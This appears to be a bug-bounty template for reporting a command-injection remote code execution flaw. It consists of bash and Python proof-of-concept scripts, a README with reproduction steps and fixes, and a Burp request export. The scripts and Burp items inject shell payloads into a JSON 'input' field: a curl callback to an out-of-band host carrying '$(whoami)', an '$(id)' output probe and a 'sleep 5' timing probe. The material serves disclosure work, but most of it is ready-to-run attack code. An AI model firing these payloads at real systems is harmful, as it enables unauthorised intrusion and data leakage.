---
type: rce
---

# RCE PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
OOB_SESSION="{OOB_SESSION}"   # Fresh interactsh session, e.g. xxx.oast.me
CANARY="{CANARY}"

echo "=== Step 1: Baseline ==="
curl -sS -o /tmp/rce_baseline.txt -w "status=%{http_code} time=%{time_total}\n" \
  -X {METHOD} "${TARGET}{ENDPOINT}" \
  -H "Content-Type: application/json" \
  -d '{"input":"hello"}'

echo "=== Step 2: OOB probe (whoami appended to callback path) ==="
PAYLOAD_OOB="; curl https://${OOB_SESSION}/${CANARY}-\$(whoami) ;"
curl -sS -X {METHOD} "${TARGET}{ENDPOINT}" \
  -H "Content-Type: application/json" \
  --data-raw "$(printf '{"input":"%s"}' "$PAYLOAD_OOB")"

echo "=== Step 3: Output probe (id) ==="
curl -sS -X {METHOD} "${TARGET}{ENDPOINT}" \
  -H "Content-Type: application/json" \
  --data-raw '{"input":"$(id)"}' | tee /tmp/rce_output.txt | head -c 500
echo ""

echo "=== Step 4: Timing probe (sleep 5) — 3 runs ==="
for i in 1 2 3; do
  (time curl -sS -o /dev/null -X {METHOD} "${TARGET}{ENDPOINT}" \
    -H "Content-Type: application/json" \
    --data-raw '{"input":"; sleep 5 ;"}') 2>&1 | grep real
done

echo ""
echo "Oracle: any of"
echo "  - OOB callback within 60s containing '${CANARY}' AND a username segment"
echo "  - id() output (uid=N(name)) in /tmp/rce_output.txt"
echo "  - timing delta >= 4500ms across 3 runs"
echo ""
echo "Poll callbacks: interactsh-client -session ${OOB_SESSION}"
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

RCE on {METHOD} {ENDPOINT}.
Confirms via 3 orthogonal channels: OOB callback, command output, timing.
"""
import json
import re
import statistics
import sys
import time

import requests

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"
METHOD = "{METHOD}"
OOB_SESSION = "{OOB_SESSION}"  # e.g. xxx.oast.me
CANARY = "{CANARY}"

OOB_PAYLOAD = f"; curl https://{OOB_SESSION}/{CANARY}-$(whoami) ;"
OUTPUT_PAYLOAD = "$(id)"
TIMING_PAYLOAD = "; sleep 5 ;"

ID_PATTERN = re.compile(r"uid=\d+\([\w.-]+\)\s+gid=\d+", re.IGNORECASE)


def send(payload: str) -> requests.Response:
    return requests.request(
        METHOD, f"{TARGET}{ENDPOINT}",
        json={"input": payload}, timeout=30,
    )


def time_send(payload: str, runs: int = 3) -> float:
    samples = []
    for _ in range(runs):
        t0 = time.time()
        send(payload)
        samples.append(time.time() - t0)
    return statistics.median(samples)


def main() -> int:
    print(f"[+] OOB probe (callback expected at https://{OOB_SESSION}/...)")
    send(OOB_PAYLOAD)

    print(f"[+] Output probe ($(id))")
    r_out = send(OUTPUT_PAYLOAD)
    output_hit = bool(ID_PATTERN.search(r_out.text))
    print(f"    id() output present in body: {output_hit}")

    print(f"[+] Timing probe (median of 3 runs)")
    base_med = time_send("hello", runs=3)
    sleep_med = time_send(TIMING_PAYLOAD, runs=3)
    delta = sleep_med - base_med
    timing_hit = 4.5 <= delta <= 7.0
    print(f"    baseline median: {base_med:.2f}s")
    print(f"    sleep-5 median:  {sleep_med:.2f}s  (delta={delta:.2f}s)")

    print()
    print("[!] Manually confirm OOB callbacks at:")
    print(f"    interactsh-client -session {OOB_SESSION}  # look for '{CANARY}' + username")

    if output_hit or timing_hit:
        print("[VULNERABLE] RCE confirmed (output and/or timing).")
        return 0
    print("[PENDING] No output/timing hit — verify OOB callbacks before declaring refuted.")
    return 2


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: Remote Code Execution
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The `input` field at `{ENDPOINT}` is concatenated into a shell command (or
similar interpreter) without sanitization. An attacker can break out of the
intended invocation using shell metacharacters (`;`, `|`, `$()`, backticks)
and execute arbitrary OS commands as the application user.

## Reproduction

### Prerequisites

- `curl` and `python3 + requests`
- A fresh Interactsh session (https://app.interactsh.com/ or self-hosted)
- `interactsh-client` for authoritative OOB polling

### Steps

1. Provision a fresh Interactsh session and substitute `{OOB_SESSION}` and
   `{CANARY}` accordingly.
2. Run `interactsh-client -session {OOB_SESSION} -json > /tmp/cb.log &`.
3. Run `python3 poc.py`.
4. Confirm at least one of:
   - **OOB**: `/tmp/cb.log` contains an entry where `path` includes
     `{CANARY}` and a `whoami` segment, with `remote-address` belonging to
     `{TARGET_HOST}`'s public IP.
   - **Output**: response body to the `$(id)` payload contains a
     `uid=N(name) gid=N(name)` token.
   - **Timing**: median latency of `sleep 5` payload exceeds baseline by
     4.5-7s across 3 runs.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- Full command execution as the application user (typically `www-data`,
  `app`, `nobody`).
- Lateral movement: read application config, secrets, database credentials.
- Pivot: bind shells, reverse shells, container escape.
- Data exfiltration via OOB once shell access is established.

## Suggested Fix

1. **Avoid shell at all costs** — use language-native APIs (`subprocess.run`
   with a list, no `shell=True`; Java `ProcessBuilder` with arg array).
2. If a shell is unavoidable, validate input against a strict allowlist
   (e.g. `^[a-zA-Z0-9_.-]+$`) and reject everything else.
3. Drop privileges of the worker process; isolate with seccomp/AppArmor.
4. Add WAF rules for known shell metacharacter patterns as defense in depth.
5. Log all command executions and alert on unexpected binaries.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Content-Type: application/json

{"input": "; curl https://{OOB_SESSION}/{CANARY}-$(whoami) ;"}
]]></request>
    <comment>RCE — OOB probe with whoami appended to callback path</comment>
  </item>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Content-Type: application/json

{"input": "; sleep 5 ;"}
]]></request>
    <comment>RCE — timing probe; expect ≥4.5s latency vs baseline</comment>
  </item>
</items>
```
